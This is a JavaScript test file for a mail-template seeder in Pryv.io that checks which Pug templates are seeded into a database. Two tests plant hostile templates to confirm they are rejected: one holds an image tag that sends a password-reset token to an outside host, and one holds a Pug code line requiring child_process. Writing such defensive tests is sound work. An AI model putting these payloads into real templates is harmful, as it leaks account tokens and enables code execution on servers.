/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const assert = require('node:assert');
const fs = require('node:fs/promises');
const path = require('node:path');
const os = require('node:os');

require('test-helpers/src/api-server-tests-config.ts');

const { seedIfEmpty } = require('../src/TemplateSeeder.ts');

/** The template set shipped with the mail component, seeded when no
 *  `templatesRootDir` is configured. */
const BUNDLED = path.resolve(import.meta.dirname, '../templates');
const EXPECTED_TYPES = ['welcome-email', 'reset-password', 'verify-email', 'email-challenge', 'mfa-change', 'external-id-released', 'account-deletion-scheduled', 'account-deletion-reminder', 'account-deletion-blocked', 'account-suspended', 'account-transfer-named', 'account-transfer-claim', 'account-transfer-started', 'account-transfer-cancelled', 'account-transfer-lapsed', 'account-transfer-completed', 'oauth-review-decision'];

function fakePlatformDB () {
  const rows = new Map();
  return {
    rows,
    async setMailTemplate (type, lang, part, pug) { rows.set(`${type}/${lang}/${part}`, pug); },
    async getAllMailTemplates () {
      return [...rows.entries()].map(([k, pug]) => {
        const [type, lang, part] = k.split('/');
        return { type, lang, part, pug };
      });
    }
  };
}

async function makeTemplatesDir () {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'mail-seeder-'));
  const write = async (rel, content) => {
    const full = path.join(dir, rel);
    await fs.mkdir(path.dirname(full), { recursive: true });
    await fs.writeFile(full, content, 'utf8');
  };
  await write('welcome-email/en/subject.pug', '| Welcome');
  await write('welcome-email/en/html.pug', 'p Hello #{username}.');
  await write('welcome-email/fr/subject.pug', '| Bienvenue');
  await write('welcome-email/fr/html.pug', 'p Bonjour #{username}.');
  await write('reset-password/en/subject.pug', '| Reset');
  await write('reset-password/en/html.pug', 'p Token #{token}');
  return dir;
}

describe('[MAILSEED] TemplateSeeder', () => {
  let templatesRootDir;

  before(async () => { templatesRootDir = await makeTemplatesDir(); });
  after(async () => { await fs.rm(templatesRootDir, { recursive: true, force: true }); });

  it('[MSEED1] seeds every .pug file under <root>/<type>/<lang>/ into PlatformDB', async () => {
    const platformDB = fakePlatformDB();
    const result = await seedIfEmpty({ platformDB, templatesRootDir });
    assert.strictEqual(result.seeded, true);
    assert.strictEqual(result.count, 6);
    assert.strictEqual(platformDB.rows.get('welcome-email/en/subject'), '| Welcome');
    assert.strictEqual(platformDB.rows.get('welcome-email/fr/html'), 'p Bonjour #{username}.');
    assert.strictEqual(platformDB.rows.get('reset-password/en/subject'), '| Reset');
  });

  it('[MSEED2] is a no-op when PlatformDB already holds mail-template rows', async () => {
    const platformDB = fakePlatformDB();
    platformDB.rows.set('pre-existing/en/subject', '| already-here');
    const result = await seedIfEmpty({ platformDB, templatesRootDir });
    assert.strictEqual(result.seeded, false);
    assert.strictEqual(result.reason, 'already-seeded');
    assert.strictEqual(platformDB.rows.size, 1, 'no new rows added');
  });

  it('[MSEED3] skips with reason when templatesRootDir is not set', async () => {
    const platformDB = fakePlatformDB();
    const result = await seedIfEmpty({ platformDB, templatesRootDir: null });
    assert.strictEqual(result.seeded, false);
    assert.strictEqual(result.reason, 'templatesRootDir-not-set');
  });

  it('[MSEED4] skips with reason when templatesRootDir is missing on disk', async () => {
    const platformDB = fakePlatformDB();
    const result = await seedIfEmpty({
      platformDB,
      templatesRootDir: '/tmp/does-not-exist-' + Date.now()
    });
    assert.strictEqual(result.seeded, false);
    assert.strictEqual(result.reason, 'root-unreadable');
  });

  it('[MSEED5] the bundled template set seeds every type in en and fr, subject and html', async () => {
    const platformDB = fakePlatformDB();
    const result = await seedIfEmpty({ platformDB, templatesRootDir: BUNDLED });
    assert.strictEqual(result.seeded, true);
    assert.strictEqual(result.count, EXPECTED_TYPES.length * 2 * 2);
    for (const type of EXPECTED_TYPES) {
      for (const lang of ['en', 'fr']) {
        for (const part of ['subject', 'html']) {
          assert.ok(platformDB.rows.has(`${type}/${lang}/${part}`), `${type}/${lang}/${part} missing`);
        }
      }
    }
  });

  it('[MSD7] a file that is not allowed is not seeded, the shipped template is in its place (both parts)', async () => {
    const dir = await makeTemplatesDir();
    try {
      await fs.writeFile(path.join(dir, 'reset-password/en/html.pug'), '| <img src="//other.example/?t=#{RESET_TOKEN}">', 'utf8');
      const platformDB = fakePlatformDB();
      const result = await seedIfEmpty({ platformDB, templatesRootDir: dir });
      assert.strictEqual(result.count, 6);
      for (const part of ['subject', 'html']) {
        assert.strictEqual(platformDB.rows.get('reset-password/en/' + part), await fs.readFile(path.join(BUNDLED, 'reset-password/en', part + '.pug'), 'utf8'));
      }
      assert.strictEqual(platformDB.rows.get('welcome-email/en/subject'), '| Welcome', 'the allowed files are seeded');
    } finally {
      await fs.rm(dir, { recursive: true, force: true });
    }
  });

  it('[MSEED6] does not seed a template outside the allowed Pug subset or with a bad segment', async () => {
    const dir = await makeTemplatesDir();
    try {
      await fs.mkdir(path.join(dir, 'code-email/en'), { recursive: true });
      await fs.writeFile(path.join(dir, 'code-email/en/html.pug'), "- require('child_process')\np x", 'utf8');
      await fs.mkdir(path.join(dir, 'Upper/en'), { recursive: true });
      await fs.writeFile(path.join(dir, 'Upper/en/html.pug'), 'p x', 'utf8');
      const platformDB = fakePlatformDB();
      const result = await seedIfEmpty({ platformDB, templatesRootDir: dir });
      assert.strictEqual(result.count, 6, 'only the six valid rows');
      assert.ok(!platformDB.rows.has('code-email/en/html'));
      assert.ok(!platformDB.rows.has('Upper/en/html'));
    } finally {
      await fs.rm(dir, { recursive: true, force: true });
    }
  });
});
